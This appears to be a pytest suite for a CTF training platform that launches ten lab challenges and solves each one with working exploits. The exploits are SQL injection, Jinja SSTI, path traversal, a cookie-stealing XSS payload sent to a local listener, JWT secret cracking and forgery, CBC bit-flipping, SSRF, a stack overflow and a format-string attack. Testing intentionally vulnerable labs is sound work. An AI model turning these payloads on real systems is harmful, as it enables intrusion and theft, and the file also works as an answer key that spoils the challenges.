"""Solve test 10 challenge live (8 layanan HTTP + 2 target binary TCP) lewat API peserta.

Setiap test: start lab -> eksploitasi target nyata -> dapatkan flag -> submit -> stop lab.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import http.server
import json
import re
import socket
import struct
import subprocess
import threading
import time
import urllib.parse

import pytest
import requests

FLAG_RE = re.compile(r"LKS\{[A-Za-z0-9_:-]+\}")


def _flag(text: str) -> str:
    match = FLAG_RE.search(text)
    assert match, f"Flag tidak ditemukan pada output: {text[:400]!r}"
    return match.group(0)


def _start(client, cid: str) -> dict:
    r = client.post(f"/api/challenges/{cid}/lab/start")
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["running"] is True
    return body


def _solve_and_verify(client, cid: str, flag: str, base_points: int) -> None:
    r = client.post(f"/api/challenges/{cid}/submit", json={"flag": flag})
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["correct"] is True, (flag, body)
    assert body["status"] == "solved"
    assert body["score"] == base_points
    detail = client.get(f"/api/challenges/{cid}").json()
    assert detail["progress"]["status"] == "solved"
    assert detail["progress"]["score"] == base_points


def _download(client, cid: str, name: str) -> bytes:
    listing = client.get(f"/api/challenges/{cid}/files").json()["files"]
    item = next(f for f in listing if f["name"] == name)
    r = client.get(item["download_url"])
    assert r.status_code == 200
    return r.content


# ------------------------- solvers -------------------------


def solve_05(client):
    cid = "05-web-idor-invoice"
    lab = _start(client, cid)
    base = lab["target_url"]
    s = requests.Session()
    r = s.post(f"{base}/api/login", json={"username": "peserta", "password": "peserta123"}, timeout=10)
    r.raise_for_status()
    me = s.get(f"{base}/api/me", timeout=10).json()
    assert me.get("id") == 1001 or me.get("user", {}).get("id") == 1001
    own = s.get(f"{base}/api/profile/1001", timeout=10)
    assert own.status_code == 200 and not FLAG_RE.search(own.text)
    other = s.get(f"{base}/api/profile/1002", timeout=10)
    other.raise_for_status()
    return _flag(other.text)


def solve_06(client):
    cid = "06-web-sqli-login"
    lab = _start(client, cid)
    base = lab["target_url"]
    bad = requests.post(f"{base}/api/login", json={"username": "admin' -- -", "password": "x"}, timeout=10)
    bad.raise_for_status()
    # Pastikan form-encoded juga menerima payload yang sama (kontrak README).
    form = requests.post(f"{base}/api/login", data={"username": "admin' -- -", "password": "x"}, timeout=10)
    assert form.status_code == 200
    assert _flag(bad.text) == _flag(form.text)
    return _flag(bad.text)


def solve_07(client):
    cid = "07-web-ssti-preview"
    lab = _start(client, cid)
    base = lab["target_url"]
    probe = requests.post(f"{base}/api/preview", json={"template": "total {{ 7*7 }}"}, timeout=10)
    probe.raise_for_status()
    assert "49" in probe.json()["rendered"]
    r = requests.post(
        f"{base}/api/preview",
        json={"template": "{{ cycler.__init__.__globals__.os.environ.get('LAB_FLAG') }}"},
        timeout=10,
    )
    r.raise_for_status()
    return _flag(r.json()["rendered"])


def solve_08(client):
    cid = "08-web-lfi-gateway"
    lab = _start(client, cid)
    base = lab["target_url"]
    ok = requests.get(f"{base}/api/files", params={"name": "welcome.txt"}, timeout=10)
    assert ok.status_code == 200 and "Selamat datang" in ok.text
    r = requests.get(f"{base}/api/files", params={"name": "../private/secret/flag.txt"}, timeout=10)
    r.raise_for_status()
    return _flag(r.text)


def solve_09(client):
    cid = "09-web-xss-guestbook"
    lab = _start(client, cid)
    base = lab["target_url"]
    captured: dict[str, str] = {}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            captured["path"] = self.path
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *args):  # noqa: D401
            return

    server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    listener_port = server.server_address[1]
    try:
        payload = (
            '<script>new Image().src="http://127.0.0.1:'
            + str(listener_port)
            + '/?c="+encodeURIComponent(document.cookie)</script>'
        )
        r = requests.post(
            f"{base}/api/guestbook", json={"author": "tamu", "content": payload}, timeout=10
        )
        r.raise_for_status()
        assert r.json()["stored"] is True
        r = requests.post(f"{base}/api/report", timeout=60)
        assert r.status_code == 200, r.text
        deadline = time.time() + 10
        while "path" not in captured and time.time() < deadline:
            time.sleep(0.2)
        assert "path" in captured, "Admin bot tidak menghubungi listener"
        decoded = urllib.parse.unquote(captured["path"])
        assert "admin_flag=" in decoded
        return _flag(decoded)
    finally:
        server.shutdown()
        server.server_close()


def solve_10(client):
    cid = "10-web-jwt-weak-secret"
    lab = _start(client, cid)
    base = lab["target_url"]
    wordlist = _download(client, cid, "wordlist.txt").decode("utf-8").splitlines()
    r = requests.post(f"{base}/api/login", json={"username": "siswa", "password": "siswa123"}, timeout=10)
    r.raise_for_status()
    token = r.json()["token"]
    h, p, s = token.split(".")
    secret = None
    for word in wordlist:
        sig = (
            base64.urlsafe_b64encode(hmac.new(word.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
            .rstrip(b"=")
            .decode()
        )
        if hmac.compare_digest(sig, s):
            secret = word
            break
    assert secret, "Secret JWT tidak ditemukan di wordlist publik"

    def b64e(b: bytes) -> str:
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

    header = b64e(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    now = int(time.time())
    payload = b64e(
        json.dumps(
            {"sub": "siswa", "role": "admin", "iat": now, "exp": now + 3600}, separators=(",", ":")
        ).encode()
    )
    sig = b64e(hmac.new(secret.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest())
    forged = f"{header}.{payload}.{sig}"
    denied = requests.get(f"{base}/api/admin", headers={"Authorization": f"Bearer {token}"}, timeout=10)
    assert denied.status_code == 403
    r = requests.get(f"{base}/api/admin", headers={"Authorization": f"Bearer {forged}"}, timeout=10)
    r.raise_for_status()
    assert r.json().get("admin") is True
    return _flag(r.text)


def solve_14(client):
    cid = "14-crypto-aes-cbc-bitflip"
    lab = _start(client, cid)
    base = lab["target_url"]
    tok = requests.get(f"{base}/api/token", timeout=10).json()
    iv = bytearray.fromhex(tok["iv"])
    old, new = b"role=guest", b"role=admin"
    for i, (a, b) in enumerate(zip(old, new)):
        iv[i] ^= a ^ b
    r = requests.get(
        f"{base}/api/flag", params={"iv": iv.hex(), "ciphertext": tok["ciphertext"]}, timeout=10
    )
    r.raise_for_status()
    body = r.json()
    assert body.get("peran") == "admin"
    return _flag(r.text)


def solve_26(client):
    cid = "26-web-ssrf-preview"
    lab = _start(client, cid)
    base = lab["target_url"]
    direct = requests.get(f"{base}/internal/metadata", timeout=10)
    assert direct.status_code == 403
    r = requests.post(f"{base}/api/fetch", json={"url": f"{base}/internal/metadata"}, timeout=10)
    r.raise_for_status()
    body = r.json()
    return _flag(json.dumps(body))


def _nm_symbol(client, cid: str, binary_name: str, symbol: str):
    import tempfile
    import os

    blob = _download(client, cid, binary_name)
    tmp = tempfile.NamedTemporaryFile(prefix=f"lks-{cid}-", suffix=f"-{binary_name}", delete=False)
    tmp.write(blob)
    tmp.close()
    try:
        os.chmod(tmp.name, 0o755)
        nm = subprocess.run(["nm", tmp.name], capture_output=True, text=True, check=True).stdout
        match = re.search(rf"^([0-9a-f]+)\s+\w\s+{re.escape(symbol)}$", nm, re.M)
        assert match, f"Simbol {symbol} tidak ditemukan di {binary_name}"
        return int(match.group(1), 16), tmp.name
    finally:
        try:
            os.unlink(tmp.name)
        except OSError:
            pass


def _tcp_exchange(host: str, port: int, payload: bytes, newline: bool = False) -> bytes:
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(payload + (b"\n" if newline else b""))
        sock.shutdown(socket.SHUT_WR)
        chunks = []
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    return b"".join(chunks)


def solve_19(client):
    cid = "19-binary-stack-bof"
    lab = _start(client, cid)
    win, _path = _nm_symbol(client, cid, "vuln", "win")
    payload = b"A" * 104 + struct.pack("<Q", win)
    output = _tcp_exchange(lab["host"], lab["port"], payload).decode("latin-1")
    return _flag(output)


def solve_20(client):
    cid = "20-binary-format-string"
    lab = _start(client, cid)
    flag_buf, _path = _nm_symbol(client, cid, "fmt", "flag_buf")
    payload = b"%7$s" + b"A" * 4 + struct.pack("<Q", flag_buf)
    output = _tcp_exchange(lab["host"], lab["port"], payload, newline=True).decode("latin-1")
    return _flag(output)


LIVE = [
    ("05-web-idor-invoice", solve_05, 100),
    ("06-web-sqli-login", solve_06, 100),
    ("07-web-ssti-preview", solve_07, 200),
    ("08-web-lfi-gateway", solve_08, 100),
    ("09-web-xss-guestbook", solve_09, 200),
    ("10-web-jwt-weak-secret", solve_10, 200),
    ("14-crypto-aes-cbc-bitflip", solve_14, 300),
    ("26-web-ssrf-preview", solve_26, 200),
    ("19-binary-stack-bof", solve_19, 300),
    ("20-binary-format-string", solve_20, 300),
]


@pytest.mark.parametrize("cid,solver,base_points", LIVE, ids=[x[0] for x in LIVE])
def test_live_challenge_solved_via_real_target(client, cid, solver, base_points):
    try:
        flag = solver(client)
        _solve_and_verify(client, cid, flag, base_points)
    finally:
        r = client.post(f"/api/challenges/{cid}/lab/stop")
        assert r.status_code == 200
        assert r.json()["running"] is False
